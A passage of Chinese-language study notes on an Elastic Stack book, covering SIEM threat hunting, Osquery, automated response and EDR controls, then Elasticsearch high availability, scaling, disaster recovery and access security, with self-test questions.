> [!info] 建议复习原书图表：第 392 页 - 图 12.21 Threat intelligence dashboard for IOC feeds
> 核心结论：**IOC feed 的接入成本最低、见效最快**，是给告警"加注释"的第一选择。

**方式二：在数据摄入路径上配置自定义数据富化管道**（p392-393）

常见用例：

| 富化类型 | 具体做法 |
| --- | --- |
| 主机资产标记 | 用资产元数据给主机打标签（数据中心/位置、criticality、安全与适用的合规标准） |
| IP 富化 | 用**子网信息**与**地理位置信息**富化 IP |
| 用户名富化 | 用目录元数据富化用户名（职位、部门、休假申请等） |
| 日志可读性 | 为特定 event code/ID 添加**人类可读的描述**，让日志更易读 |

> [!note] 跨章回顾
> - **Enrich processor 做数据富化**见第 4 章（**Ingest Pipeline**）。
> - **用 **Logstash** 做数据富化**见第 7 章。
> - 即：**富化既可以在 Elasticsearch  ingest 层做，也可以在 Logstash 层做**，取决于你希望富化发生在管道哪一段。

##### 12.3.5 让团队在环境中猎捕对抗行为（p393）

- **威胁在持续演进，你的检测控制也必须随之演进**：持续评估安全态势并更新控制，才能跑在对手前面。

**何时启动主动狩猎**（p393）：

- 检测控制**发现对手接近你环境的方式存在趋势或模式**。
- 威胁情报与开源情报**给出潜在入侵企图的早期预警**。
- **渗透测试或漏洞评估报告**指出环境中的薄弱环节。

**团队应能用 SIEM 做到**（p393-394）：

1. **提出狩猎的假设或范围**（hypothesis / scope）。
2. **在足够长的时间跨度上分析相应数据**——可以用 machine learning jobs、dashboard/report，也可以**深入原始事件做过滤、搜索与 pivot**。
3. **识别恶意活动或对抗行为的 pattern、tactic、technique**。
4. **用狩猎发现改进威胁检测控制**。

> [!info] 建议复习原书图表：第 394 页 - 图 12.22 Continuous loop for threat hunting in a SOC
> 核心结论：**威胁狩猎是一个"假设 → 分析 → 识别 → 改进检测"的持续闭环**，而不是一次性动作。

**SIEM 提供的狩猎界面**（p394-396）：

| 视图 | 作用 |
| --- | --- |
| **Hosts view** | 给出主机关键活动的总览，包括**认证事件、uncommon processes、异常活动**；可作为狩猎起点，再 pivot 到其他区域深入调查 |
| **Network view** | 给出环境中**所有网络活动的整体理解**，提供高层指标以及 **flow 级与 protocol 级信息**，覆盖 **DNS、HTTP、TLS** |

> [!info] 建议复习原书图表：第 394 页 - 图 12.23 Host details interface；第 395 页 - 图 12.24 Network details interface
> 核心结论：**无论底层数据源是什么，SIEM 都提供经过整理的统一界面理解主机与网络活动**，这补齐了 Kibana 仪表盘的分析能力。

**Osquery Manager 集成（ad hoc 提问）**（p395-396）：

- 团队还可以**通过 Elastic Agent 上的 Osquery Manager 集成，对主机提出临时（ad hoc）问题**。**Osquery 是一种类 SQL 的 schema，可被用来 instrument 主机操作系统**。
- Osquery schema 文档：`https://osquery.io/schema/4.9.0`
- 操作：**进入 Osquery app，对运行 Elastic Agent 的主机执行 live query**。下面这条查询返回 **Debian 系主机上安装的所有软件包**：

```sql
SELECT * FROM deb_packages
```

- **查询结果可以在 Discover 中查看**，并用于**可视化、安全检测**以及 Kibana 上的其他用例；也**可以配置 scheduled queries 自动带入临时数据**。
- 这让团队在**狩猎威胁或调查事件**时，能够对环境提出范围很广的问题。

> [!info] 建议复习原书图表：第 396 页 - 图 12.25 Live query results for all packages on the Debian host
> 核心结论：**Osquery 把"临时问主机一个问题"变成 SQL 查询**，是狩猎阶段的利器；结果同样沉淀回 Elasticsearch 供检测与可视化复用。

##### 12.3.6 提供告警、集成与响应动作（p397）

> [!note] 核心考点
> **规模化安全团队能力、同时保证响应一致且恰当的最佳方式，是在 SIEM 内利用自动化与集成式响应动作。** 很大一部分安全检测是重复性的，响应/修复动作相对直接——把它自动化，就能把分析师解放出来处理更复杂的检测。

**示例**（p397）：检测规则发现**针对你对外 web 资产的 bot 扫描活动**。与其让分析师调查告警并手动更新防火墙规则封禁违规源 IP，**不如从 SIEM 直接自动化整个流程**。

**SIEM 常见下游集成**（p397-398）：

| 集成对象 | 典型动作 |
| --- | --- |
| 基础设施配置管理平台 | **重刷受感染端点（flashing infected endpoints）、打安全补丁**等 |
| 身份与访问管理（IAM）系统 | **暂停或停用用户账户、撤销对应用的访问、更新应用权限**等 |
| 防火墙 | **封禁 IP/端口段访问关键基础设施** |
| IT 服务管理（ITSM）软件 | **安全事件上报**，管理与组织其他部分的事件响应与服务交付工作流 |
| 安全编排自动化与响应（SOAR）平台 | **自动化安全事件的数据收集与分析**，并定义响应事件的自动化逻辑 |
| 端点安全 / EDR 平台 | **隔离主机、下载文件用于取证、运行自定义脚本修复事件** |

**Elastic SIEM × Endpoint Security EDR**（p398）：

- **Elastic SIEM 与 Endpoint Security EDR 解决方案集成，可在主机设备上提供 host isolation 与其他响应动作。**

**主机隔离（host isolation）实操**（p398）：

1. **当你怀疑可能存在失陷、但在采取决定性行动前还需要更多时间调查时，主机隔离非常有用。**
2. **打开告警，点击 `Take action` 按钮，选择 `Isolate host`**，在你调查并实施必要修复期间把该机器从网络其余部分隔离（cordon off）。
3. **主机仍可继续被 Elastic Security 访问用于调查，但无法与其他系统通信。**
4. **可以为响应动作维护 comment log**；主机状态随后应显示为 **`Isolating`**。

> [!info] 建议复习原书图表：第 398 页 - 图 12.26 Host isolation response interface；第 399 页 - 图 12.27 Host details after successful isolation
> 核心结论：**隔离 ≠ 断联 Elastic Security**：主机被隔离后仍能被调查，只是不能横向通信，这是"边查边防"的关键设计。

- **Kibana alerting 与 actions 已与 SIEM 的 detection engine 集成**，可以为每条检测规则按需配置一系列响应动作（回顾第 8 章 **Kibana** 告警）。

> [!info] 建议复习原书图表：第 399 页 - 图 12.28 Integration actions for detection rules
> 核心结论：**"规则 → 动作"绑定在同一界面完成**，不需要另接一套自动化引擎即可落地响应。

##### 12.3.7 随数据量与合适的保留期轻松扩展（p399）

- **SIEM 的威胁检测能力，只取决于你在环境中的可见性水平**。随着检测、分析与自动化响应逐渐成熟，团队通常需要**接入更多遥测源**；组织增长、环境演进也会带来同样需求。
- **目标：让安全团队在不与环境的增长速度同比例扩招分析师的前提下，更主动地做检测。** SIEM 必须能**按所需的每秒事件吞吐、检测运行次数、仪表盘/报告需求**相应扩展。

**数据保留期（retention）考量**（p400）：

- 需要为日志与遥测配置**满足威胁检测、调查、狩猎、报告与合规要求的保留期**；**某些组织还受适用法规约束必须保留最短期限**。
- **安全失陷的平均驻留时间（dwell time）可能长达数月，有时甚至数年**——团队必须能**回溯足够长的时间**来检测与修复这类威胁。
- 因此：**一个有效的 SIEM 必须支持长期保留与查询，且方式要实用、成本可控。**

**Elastic SIEM 的应对策略**（p400-401）：

| 手段 | 作用 |
| --- | --- |
| Elasticsearch 作为数据层 | **分布式、高度可扩展**的数据存储，**可轻松横向扩展**以承载 SIEM 所需的摄入与搜索吞吐 |
| **Data tiers** | 让团队对**存储成本与搜索性能做细粒度决策**，使长期保留与长期检索都变得可行 |
| **ILM** | 为数据源配置**自定义保留期**；并定义数据随老化在 **hot、warm、cold、frozen** 各层之间如何流动（不同数据源被使用的方式随数据变老而改变） |
| 噪声过滤 | SIEM 可**从数据源中过滤掉噪声事件**，在提升数据质量的同时优化资源利用 |
| **Data frame transforms** | 对数据进行 **pivot 并汇总关键指标或数据点**用于长期保留。**对 metric 数据尤其重要**：随时间的原始粒度记录并不重要，但**周期性汇总可以保留关键趋势与洞察** |
| Elastic Agent + Fleet | 支持**持续将数据接入平台**的理念，让团队跟上环境、数据源与新发现的可见性缺口的演进 |

> [!note] 跨章回顾
> 可扩展性、tiers、生命周期管理与 data frame transform 分别在**第 3 章（Indexing and Searching for Data）与第 4 章（Leveraging Insights and Managing Data on Elasticsearch）**讲过。

**数据可见性与覆盖清单**（p401）——团队应为环境考虑以下方面：

- **端点日志**（操作系统与关键应用）、**指标**，以及**完整的 EDR 遥测（包括 file 与 network 事件）**以获得完整可见性
- **基础设施日志与指标**，包括云或平台提供商的覆盖
- **网络与基础设施设备的日志与指标**：防火墙、VPN 网关、企业 web 代理、内部 DNS 与 DHCP 基础设施等
- **云上 SaaS 或外部托管组件的日志**：邮件、生产力与协作软件
- **安全工具的输出**：漏洞扫描器、资产发现系统、IDS/IPS、数据泄露防护（DLP）、网络流量分析工具
- **业务关键应用与服务的审计日志**
- **威胁情报 feed 与内部资产/实体 feed**，用于富化

> [!info] 建议复习原书图表：第 401 页 - 图 12.29 SIEM capability and visibility maturity
> 核心结论：**SIEM 平台的能力成熟度，是随着"正确的数据被接入"而演进的**；团队通常在发现并补齐可见性缺口的同时，持续改进检测、调优告警并构建工作流。

#### 12.4 在 SOC 中利用端点检测与响应（EDR）（p402）

> [!abstract] EDR 定位
> **EDR 解决方案是一种基于主机的安全控制，用于检测、预防并响应你的端点与基础设施主机上的安全威胁。** 它通过**持续收集并监控来自主机操作系统的丰富端点遥测**来发现威胁——**遥测在端点上边收集边分析**，以发现潜在安全问题。

**EDR 与传统反病毒的差异**（p402）：

| 维度 | 传统反病毒 | EDR |
| --- | --- | --- |
| 依据 | **签名（signatures）** | **威胁更动态的行为层面** |
| 目标 | 已知恶意文件 | **indicators of attack（IOA）** |
| 应对新型威胁 | 难以扩展（每天涌现数百万、且常为 polymorphic 的新威胁） | **可规模化** |
| 上下文 | 有限 | **具备完整上下文信息**（对端点上所有活动有良好可见性） |

- **端点在任何环境中通常拥有最大的攻击面**（由用户与其交互、工作方式决定）。
- **由于威胁是在真实端点上被实时检测到的，EDR 天然适合同时实施自动预防控制，在威胁造成实际损害之前就阻止它**；也可以运行响应动作来缓解或修复安全问题。
- **EDR 与成熟 SOC 中的 SIEM 能力互补**：**SIEM 聚焦于跨一系列系统的集中式威胁检测，EDR 则以深度端点可见性补全整幅图景。**

**EDR 对 SOC 的价值**（p402）：

1. 对**工作站与服务器**提供**深度的、与安全相关的可见性**。
2. 能**实时防御与保护端点资产**，**没有集中式检测带来的延迟**。
3. 通过**聚焦 IOA 而非 IOC**，能够**规模化并提供及时的威胁检测与响应**。
4. 通过提供**基于主机的响应动作**，能够**自动化并简化对威胁的响应**。

**落地方式**（p402-403）：

- **Elastic Agent 上的 Endpoint Security 集成为你的 SOC 带来 EDR 能力**——已经用统一 agent 采集日志与指标的团队，可以顺带在基础设施上落地安全控制。
- **端点安全能力通过 Kibana 中的 Fleet 进行配置与管理。**

**Endpoint Security 集成当前提供的威胁控制**（p403）：

###### 1. Malware（恶意软件，p403）

- 可**阻止源自主机上二进制文件与恶意文件（如 Office 文档、PDF、宏等）的恶意活动**。
- **EDR 不依赖签名或文件哈希做威胁检测——这些方法根本无法扩展**；取而代之的是**用在不同类型环境的大批量数据上预训练好的机器学习模型，来推断活动是否恶意**。
- **每次推断都会生成一个 score 或置信区间，分数越高，对该检测的置信度越高。**
- **恶意软件模型会周期性更新并下发给 Endpoint Security agent**，以防御新型威胁。
- **检测到恶意软件时会自动加密并隔离（quarantine）**——这**禁用了恶意活动，但保留了工件用于取证分析与调查**。

###### 2. Ransomware（勒索软件，p403）

- **勒索软件是当今最普遍的端点威胁类型之一。**
- 虽然可以用与恶意软件相同的方法检测，但 **Endpoint Security 更进一步，以快速有效地阻止端点上的勒索软件攻击**：
  1. **agent 在端点的不同位置创建并策略性地分发隐藏的 canary files（金丝雀文件）**。
  2. **然后监视 canary files 的任何变更**，以便在勒索软件加密你的信息的过程中将其捕获。
  3. **如果某个进程试图操纵相关 canary files，Endpoint Security 会自动分析该行为**以判断是否为勒索软件，**并在其造成进一步破坏之前 kill 掉该进程**。

###### 3. Memory threats（内存威胁，p403）

- **内存型威胁是对手为了规避常见的基于文件事件的检测控制而做的尝试。**
- 手法：**把代码注入其他进程，完全在内存中运行；磁盘上不产生任何工件，以保持隐蔽（stealthy）**。
- **端点安全可以通过实时分析 kernel events 来检测并阻止此类攻击。**

###### 4. Malicious behavior（恶意行为，p403）

- **恶意行为检测用于在端点上寻找对抗行为的存在。**
- 做法：**在端点遥测数据上运行 **EQL** 规则**，检测**可能正在利用 defense evasion（防御规避）技术**的威胁。
- 典型例子：**检测使用 living-off-the-land（就地取材）技术的对手**——即**利用主机操作系统或环境中已有的工具与实用程序来实施攻击**。

> [!tip] 记忆锚点
> **Malware 靠预训练 ML 模型打分；Ransomware 靠 canary files；Memory threats 靠 kernel events；Malicious behavior 靠 EQL 规则。**

**端点遥测与 SIEM 的衔接**（p404）：

- **端点遥测被流式写入 Elasticsearch，并在 SIEM Detections engine 上可用**，用于自定义检测与分析用例。

**在 Windows、Mac、Linux 主机上采集的遥测事件**（p404）：

| 类别 | 事件 | 平台 |
| --- | --- | --- |
| **File** | 主机上文件的 **create、update、modify、delete** 事件 | Windows / Mac / Linux |
| **Network** | 来自端点的**网络流（network flow）事件** | Windows / Mac / Linux |
| **Process** | **进程创建事件**，包括**父子进程之间的关系** | Windows / Mac / Linux |
| **DLL 与 driver load 事件** | — | 仅 Windows 额外 |
| **DNS 查询与解析** | — | 仅 Windows 额外 |
| **Registry 事件** | — | 仅 Windows 额外 |
| **Windows Security 事件** | — | 仅 Windows 额外 |

**配置与验证实操**（p404-405）：

1. **在你的 Fleet policy 中添加 Endpoint Security 集成**，并把变更**部署到你的 agents**。
2. **在 Fleet UI 上点击 Endpoint Security policy 名称**，打开 Endpoint Security 配置页面。
3. **所有检测应默认启用且处于 prevention mode**——这意味着**除了生成供分析师调查的检测告警之外，威胁也会被阻止**。
4. **你应该能在 Security app 的 `Endpoints` 标签页中看到你的端点列表。**
5. **基础验证**：**EICAR（European Institute for Computer Anti-Virus Research）分发一个良性的文件样本，用于对 EDR 控制做基础测试**。在启用了检测或预防控制的、运行 Endpoint Security 的端点上**下载 EICAR 测试文件**，应看到：
   - **主机上弹出 Endpoint Security 集成的提示**（检测控制被触发）。
   - **SIEM 应用中出现相应的 malware prevention 告警**供进一步调查。
   - **由于端点告警带有详细的进程遥测，分析师可点击 `Analyze event` 查看该检测的进程树（process tree）**，以及与该进程关联的端点上的文件、网络及其他事件。

> [!info] 建议复习原书图表：第 404 页 - 图 12.30 Endpoints running the Endpoint Security integration；第 405 页 - 图 12.31 Endpoint Security malware prevention flyout on the host machine；图 12.32 Process analyzer view for EDR generated alerts
> 核心结论：**Process analyzer（进程树视图）是 EDR 告警调查的核心入口**——把一次告警还原成"进程 → 父子关系 → 文件/网络"的完整故事。

> [!warning] 注意（p405）
> **EICAR 文件只是用于确认检测控制已激活的测试。** 更详细的端点检测与预防能力测试，**应在安全沙箱环境中引爆（detonating）恶意软件**，或**使用适当的红队自动化脚本来模拟威胁或对抗行为**。

#### 12.5 Summary（p406）

> [!abstract] 第 12 章总结
> 1. **先看安全为何对组织重要、需要构建哪些控制来管理威胁**，以及**为何关键的指标是降低 MTTD（Mean Time to Detect）与 MTTR（Mean Time to Respond）**以维持良好安全态势。
> 2. **再看 SIEM 平台如何帮助团队集中安全可见性、威胁检测与调查能力**；一个成熟的 SIEM 部署可以**成为你 SOC 的中心**——把数据变成可行动的洞察，并触发恰当的修复或响应动作；同时梳理了构建成功安全项目所需的 SIEM 能力。
> 3. **最后看 EDR 能力如何补足 SIEM**：带来**深度的、基于主机的遥测**，同时在**最脆弱的攻击面上主动检测并阻止威胁**；**EDR 与 SIEM 能力协同工作，赋能 SOC 保卫组织**。
> 4. **下一章**：生产环境 Elastic Stack 成功部署的**架构最佳实践与指南**。

> [!question] 第 12 章自测
> 1. CIA 三元组（Confidentiality / Integrity / Availability）各自对应哪些典型威胁与控制？
> 2. 高质量安全数据源应具备哪几个特征？为什么"数据统一到 ECS"如此关键？
> 3. Elastic Security 的 6 类检测规则分别是什么？各自适用什么场景？
> 4. **Threshold 规则与 custom query 规则的区别是什么？**（提示：阈值 + 分组字段）
> 5. **EQL sequence 检测解决什么问题？** 它与"事件相关性（event correlation）"是什么关系？
> 6. **Indicator match 是主动还是反应式控制？为什么它不应作为主要检测机制？**
> 7. 检测调优（tuning）有哪三种手段？为什么它构成"检测工程 ↔ 调查"的反馈闭环？
> 8. **Osquery 是什么？举例说明一条 live query 及其结果可以怎么用。**
> 9. **EDR 与 SIEM 的分工是什么？IOA 与 IOC 的差别是什么？**
> 10. **勒索软件检测为什么要用 canary files？内存威胁为什么难以被文件级检测发现？**
> 11. Windows 主机相比 Mac/Linux 额外提供哪些端点遥测？
> 12. 长期保留与成本之间，Elastic 给出哪 6 种手段来平衡？

### 第 13 章 Architecting Workloads on the Elastic Stack（p407）

> [!abstract] 本章定位
> 前 12 章聚焦**入门**——逐个讲清核心组件、以及它们在搜索/可观测性/安全三类解决方案中的组合方式。**"入门"的最后一环，是理解如何为长期成功而架构与设计你的工作负载**：确保方案**随用例演进**、**易于运维与维护**、并且**针对工作负载的性质做到高效且合用（fit for purpose）**。
> 本章覆盖三类主题：
> 1. **为高可用、可扩展、可恢复与安全性架构 Elastic Stack 工作负载**
> 2. **使用专门架构**——**联邦搜索（federated searching）、跨集群复制（cross-cluster replication）、分层架构（tiered architectures）**——来处理复杂需求
> 3. **成功实施 Elastic 部署的考量**

#### 13.1 Architecting workloads on Elastic Stack（p408）

- **Elastic Stack 由若干基础组件构成，彼此协作处理大数据工作负载**。**由于每个组件都独立运行，栈的部署与配置方式具有极大的灵活性。**
- **你的方案架构最终归结为：你需要为环境考虑的需求或约束。**
- 思考 Elastic Stack 架构时，**把核心组件划分为若干"层（layers）"是合理的**：

> [!info] 建议复习原书图表：第 408 页 - 图 13.1 Elastic Stack components in layers
> 核心结论：**分层视角（数据采集层 → ETL 层 → 数据层 → 可视化与解决方案层）是做架构设计的起点**，每层的高可用/扩展/安全策略各不相同。

> [!warning] 易错点（p408）
> **解决方案架构师通常依据若干架构原则或最佳实践来设计关键任务平台，但这些并非非黑即白的硬性要求**——**必须结合业务的具体背景与需求一起权衡**。

#### 13.2 Designing for high availability（p409）

**定义与 SLA**（p409）：

- **高可用系统被设计为在较长时间内提供持续、不中断的功能**，做法是**消除运维中的单点故障**，并**为关键组件（如存储与数据处理）引入冗余**。
- **大规模运行 IT 运维时，软硬件故障无法被彻底消除**；高可用的意义在于**尽管底层基础设施出现（常常不可预测的）故障或错误，系统在用户需要时依然可用**。
- **常见做法是团队为平台或服务给出可用性 SLA**：**99.9% 的可用性 SLA ≈ 每天宕机 1 分 26 秒，或每年宕机 8 小时 46 分钟**。**正是这个 SLA 决定了实现所需可用性标准时的架构考量。**

**三类工作负载对应的可用性需求**（p409）：

| 工作负载 | 可用性要求 |
| --- | --- |
| **支撑全球电商站的搜索 API** | 搜索能力的可用性**直接转化为终端用户能否找到相关商品并完成交易** |
| **可观测性平台**（采集日志、指标、APM traces） | SRE 依赖该平台**检测、调查并修复环境中的问题**；**其可用性至少要与被观测环境所承诺的 SLA 相匹配** |
| **安全平台**（采集日志、指标与安全遥测） | 安全团队依赖它**在威胁伤害组织之前检测、预防并修复**；**其可用性需支撑运行安全检测与响应动作的 SLA** |

**数据层的高可用**（p409-410）：

- **通过在多个可用区（availability zones）或故障域（fault domains）中运行 Elasticsearch 节点来实现数据层高可用**：
  - **Master 节点必须跨至少三个可用区运行**，以确保集群管理与分片分配功能仍然可用。**候选 master 节点通过投票过程选出 active master 节点，至少需要三个节点参与选举才能形成多数票。** 因此——**三个节点分布在两个可用区的场景，无法为 master 节点达成足够的可用性**（即"2 AZ 放 3 master"不可取）。
  - **Data 节点必须跨至少两个、理想是三个可用区运行**，以确保**即使底层基础设施发生故障，仍有足够节点支撑读/写操作**。

> [!info] 建议复习原书图表：第 410 页 - 图 13.2 High availability for Elasticsearch and Kibana
> 核心结论：**master 3 AZ、data ≥2（理想 3）AZ**；并且**必须为索引配置至少一个副本分片**，才能支撑读写高可用（主/副本分片机制见第 3 章）。

> [!warning] Note（p410，必背数字）
> **Elasticsearch 节点间通信需要低延迟、高带宽网络**：应选择**延迟足够低（`< 15 ms`）且带宽足够高（`> 1 Gbps`）**的可用区，以保证集群高性能与稳定。
> **正因如此，通常不推荐把 Elasticsearch 集群跨广域地理区域部署。**

**可视化与解决方案层的高可用**（p410）：

- **通过跨可用区运行至少两个 **Kibana** 实例、并配置为对接底层 Elasticsearch 集群，即可实现该层高可用。**
- **Kibana 是无状态组件，使用 Elasticsearch 来持久化设置、配置与用例数据**——因此**通过在一组 Kibana 实例前做负载均衡来提升可用性相对容易**。

**数据采集、转换与摄入层的高可用考量**（p411）：

- **把 ETL 流量分布在跨两个及以上可用区的两个及以上 **Logstash** 实例上**：
  - **Beats 与 Elastic Agent 可以以 round-robin 方式在多个 Logstash 实例间做负载均衡**。
  - **在一组 Logstash 实例前放负载均衡器或反向代理**，用于处理来自 Syslog、HTTP 请求等来源的数据。
- **可以配置跨两个及以上可用区的多个 agent，从云或 SaaS 来源采集数据以实现高可用**；由于数据由多个 agent 采集，**故障时采集仍然可用**。**可以在 ETL 层或数据层做去重（deduplicate）以减少存储占用**。

> [!info] 建议复习原书图表：第 411 页 - 图 13.3 High availability for Logstash-based ETL
> 核心结论：**Logstash 本身不成集群，高可用靠"多实例 + 上游负载均衡（Beats round-robin / LB / 反向代理）"实现**——这与其"实例/管道"模型一致（见第 7 章）。

#### 13.3 Scaling your workloads with your data（p412）

**定义**（p412）：

- **可扩展系统能够跟上工作负载及其关联用例不断演进的需求**。
- 通常做法是**监控系统资源消耗，并自动增加或减少资源分配**。**有需求时加资源，需求消退时也应当移除资源以优化成本。**

**黑五大促场景下的三类用例**（p412）：

| 用例 | 扩展挑战 |
| --- | --- |
| **全球电商站搜索** | **流量可能增长 2 到 100 倍**（取决于业务）；搜索能力需相应扩展，保证客户体验与交易成功 |
| **可观测性** | 流量增长带来**相应的遥测增长**（环境变大 + 用户交互大幅增加）；**业务对性能下降或宕机的容忍度反而更低**，观测方案必须继续采集与分析遥测 |
| **安全** | **用户交互的大幅增加 + 业务的运营优先级，为对手提供了发起攻击、或藏匿于用户噪声中的"诱人事件"**；安全方案不仅要扛住数据量的增长，还要扛住**下游的安全检测、告警与响应工作流** |

**Elasticsearch 的读写扩展机制**（p412-413）：

| 操作 | 扩展方式 | 能否动态调整 |
| --- | --- | --- |
| **写入 / 摄入** | **增加索引的主分片数**以提升并发度与跨节点资源可用性 | **不能**——**索引创建后主分片数不可变（immutable）**；因此**纵向扩展写入吞吐相对容易，但基于流量变化动态伸缩 Elasticsearch 资源并不轻松** |
| **读取** | **由副本分片承担** | **可以**——**副本数在索引创建后可动态设置与更新**（更新索引 settings 即可），因此**在底层节点资源充足的前提下扩展读吞吐相对容易** |

**动态扩展写入性能的变通策略**（p413）：

- **系统可监控写入吞吐，并周期性地创建具有合适主分片数的新索引**来承载工作负载。
- 某些用例还可以**把数据动态拆分（split）到一组分片数各异的索引池中用于写入**。**由于搜索可以轻松跨一系列索引或 index pattern 运行，这一策略不会影响数据写入后的消费方式。**
- **可用自动化/编排脚本向 Elasticsearch 集群添加更多 data 节点**以应对资源使用，并**确保主分片与副本分片在 data 节点间均匀分布以获得最佳性能**。
- **Elasticsearch 集群指标可用于监控资源消耗，并按需触发相应的扩展策略。**

> [!warning] Note（p413）
> **Elasticsearch 的扩缩容操作（增删节点与索引）会伴随短暂的性能开销**，因为**集群状态要更新、分片要重新分布**。**要权衡自动化伸缩的灵敏度与响应速度，以平衡这一影响。**

**缩容（scale down）注意事项**（p413）：

- **Elasticsearch 采用 distribute-first（优先分布）的分片分配策略，分片通常均匀铺在所有节点上**。
- 因此：**在把节点移出集群之前，必须先对集群应用分片分配规则把该节点上的分片腾空（vacate）**，以把性能影响降到最低。

**存储扩展与磁盘水位线**（p413）：

- **有长期数据保留需求的工作负载，需要相应地进行容量规划与扩展**，确保在所需保留期内有足够的磁盘容量；**这对时间序列数据源尤其适用**——读写吞吐相对恒定，但数据量随时间累积。
- **磁盘水位线（必背）**：

| 磁盘使用率 | Elasticsearch 行为 |
| --- | --- |
| **85%** | **不会**把分片分配到该节点 |
| **90%** | **尝试**把分片从该节点移走 |
| **95%** | **在该分片上启用 read-only block，Elasticsearch 停止接受该分片的新写入** |

- 磁盘分配设置参考：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/modules-cluster.html#disk-based-shard-allocation`
- **存储扩展方式：监控 data 节点的磁盘使用率，按需向集群添加节点以提升总存储容量。**

**Kibana 与 Logstash 层的扩展**（p414）：

- **Kibana 主要是 CPU 密集型（CPU-bound）组件，可基于流量轻松动态扩缩。** 需考量：
  - **并发使用 Kibana 做搜索、可视化与调查的用户数**（含网络连接数）。
  - **运行在 Kibana 上的告警（alerts）与报表（reporting）任务数量**；还要考虑**告警、检测逻辑与响应动作的复杂度**——**其执行上下文会消耗资源**。
- **Logstash 同样是 CPU 密集型组件，可通过在负载均衡配置下增加实例来轻松扩展**；扩展决策可基于各组件的监控指标做出。
- **团队可以通过针对集群运行定期的性能基准测试（benchmarks）来衡量系统可扩展性**。**当无法或不希望自动扩展时，可以利用容量规划（capacity planning）来预测数据增长以及运行栈各层所需的相应资源。**

#### 13.4 Recovering your workloads from disaster（p414）

**灾难场景**（p414）：

- **多个可用区或故障域的丢失**（自然灾害、大范围停电、网络故障）
- **大范围硬件故障导致的数据或系统状态丢失**
- **恶意或无心的人为行为造成的系统与数据损坏**

**两个关键目标（必背缩写）**（p415）：

| 目标 | 定义 |
| --- | --- |
| **RTO（Recovery Time Objective）** | **从灾难状态恢复系统所允许的最长持续时间** |
| **RPO（Recovery Point Objective）** | **灾难期间可容忍丢失的数据量或状态量的容限** |

> [!note] 核心考点
> **你选择的目标取决于工作负载的关键性与性质，以及你可支配的资源与约束。**

**方案一：Active/active 架构**（p415）

- **需要运行两个完全冗余的 Elasticsearch 集群，理想情况下位于不同地理区域**，以隔离潜在的灾难场景。**若灾难中损失一个集群，则有一个功能完备的 secondary 集群可继续无中断地服务流量。**

> [!info] 建议复习原书图表：第 415 页 - 图 13.4 Active/active architecture for Elasticsearch
> 核心结论：**双集群同时承载流量，灾难切换无感知，代价是双倍资源。**

**Active/active 的考量（A–E，p416）**：

- **A. 数据必须被摄入到两个集群中以保持同步。**
- **B. 状态、设置与集群配置需要周期性同步或复制到两个集群**，**包括对齐两个集群的升级与维护计划**。
- **C. 该方案需要大致双倍的算力与存储资源**被供给与维护；**好处是可以通过把用户流量分摊到两个活动集群来提升性能吞吐**。
- **D. 灾难发生时若所有流量由单个集群承担，用户可能经历摄入与搜索的性能下降**；**具备扩展部署的能力可以缓解此问题**。
- **E. 该方法可以支撑非常小且严格的 RTO 与 RPO 要求，代价是成本翻倍。**

**方案二：Active/passive 架构**（p416）

- **在冗余区域中供给一个 secondary 或 fallback 集群，它在灾难发生前保持休眠（dormant）**。**当主集群失效时，secondary 集群可被拉起（ramped up）接管工作负载并服务流量，直到主集群恢复。**

> [!info] 建议复习原书图表：第 416 页 - 图 13.5 Active/passive architecture for Elasticsearch
> 核心结论：**平时只有主集群工作，备集群灾难时才供给，成本显著降低但 RTO/RPO 更大。**

**Active/passive 的考量（A–D，p417）**：

- **A. 在 secondary 集群投入使用前，需要先在其中恢复或还原数据，这会在切换之间引入一段潜在的停机时间。**
- **B. 正常运行时，两个集群之间不必保持状态、设置与集群配置的同步**，因为**它们不需要协同服务流量**。
- **C. passive 集群只需在灾难发生时才被供给与拉起**，**可以大幅削减运行该工作负载的相关基础设施成本**。
- **D. 该方法通常带来略高的 RPO 与 RTO 容限，以换取更低的成本。**

**快照（Snapshot）机制**（p417）：

- **Elasticsearch 集群的数据与状态可使用 Snapshot 功能进行备份与恢复。**
- **Snapshot 可被设置为周期性地把备份写入廉价且持久的对象存储服务，如 AWS S3 与 Google Cloud Storage。**
- **Snapshot 可按需恢复**，**也可用于支撑 frozen data nodes，以对归档数据做搜索与聚合。**

**Snapshot 的考量（p417-418）**：

- **可以在运行中的集群上做快照**；**资源充足的集群在做快照时不应出现搜索与摄入的性能下降**。
- **快照创建的是包含你数据的底层 Lucene 段（segments）的副本。快照不包含原始数据，只能在版本匹配的 Elasticsearch 集群上恢复。**
- **snapshot repository 用于定义快照的目的地。**
- **Snapshot Life Cycle Management（SLM）策略**可用于定义各种配置与保留行为，**包括快照的周期、复制哪些数据、以及快照在被删除前保留多久**。
- **快照是增量（incremental）的**：**由于 Lucene 段不可变，快照只需跟踪集群中的所有段并按需复制新的段。因此，在你的存储服务上消耗的存储空间大致等于你的主分片大小。**

- 参考文档：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/snapshot-restore.html`

**其他组件的灾难恢复**（p418）：

- **由于 Kibana 与 Logstash 工作负载是无状态的，在灾难场景中恢复它们相对容易。**
- **此外，Logstash 可配置为使用持久化队列（persistent queue），以确保在"事件已被 Logstash 接收但尚未摄入 Elasticsearch"之间发生故障时数据不丢失。**
  - 参考文档：`https://www.elastic.co/guide/en/logstash/8.0/persistent-queues.html`
- **一些关键任务 ETL 工作负载还可以使用消息流/排队平台（如 Kafka、AWS Kinesis、GCP Pub/Sub）来提升弹性并引入消息投递保证**。该架构**也可用于在需要时把数据重放（replay）到第二个集群以做 DR**。

> [!tip] 记忆锚点
> **DR 三件套：Snapshot/SLM（数据层备份） + Logstash persistent queue（ETL 层不丢数） + Kafka/Kinesis/Pub-Sub（可重放缓冲层）。**

#### 13.5 Securing your workloads on Elastic Stack（p418）

> [!note] 核心原则
> **即使是单一安全控制被正确实施，也很难保证其有效性。因此团队通常采用纵深防御（defense in depth）的思路，在解决方案的所有层上部署多重安全控制。** 这**消除了任何单点故障（常常位于方案边界），并限制任何潜在安全控制失陷的爆炸半径（blast radius）**。

##### 13.5.1 Securing access to your data（p419）

- **Elastic Stack 上的访问控制主要发生在 Elasticsearch 集群上。**
- **用户请求（可源自 Kibana、Logstash 或 Elasticsearch REST API 接口）由 Elasticsearch 进行认证（authentication）以确认用户身份。**
- **Elasticsearch 支持一系列认证机制：native、公钥基础设施（PKI）、API key、Active Directory、以及基于 SAML 的认证。**
- **随后请求会针对用户所映射到的 Elasticsearch security role 进行授权（authorization）。**
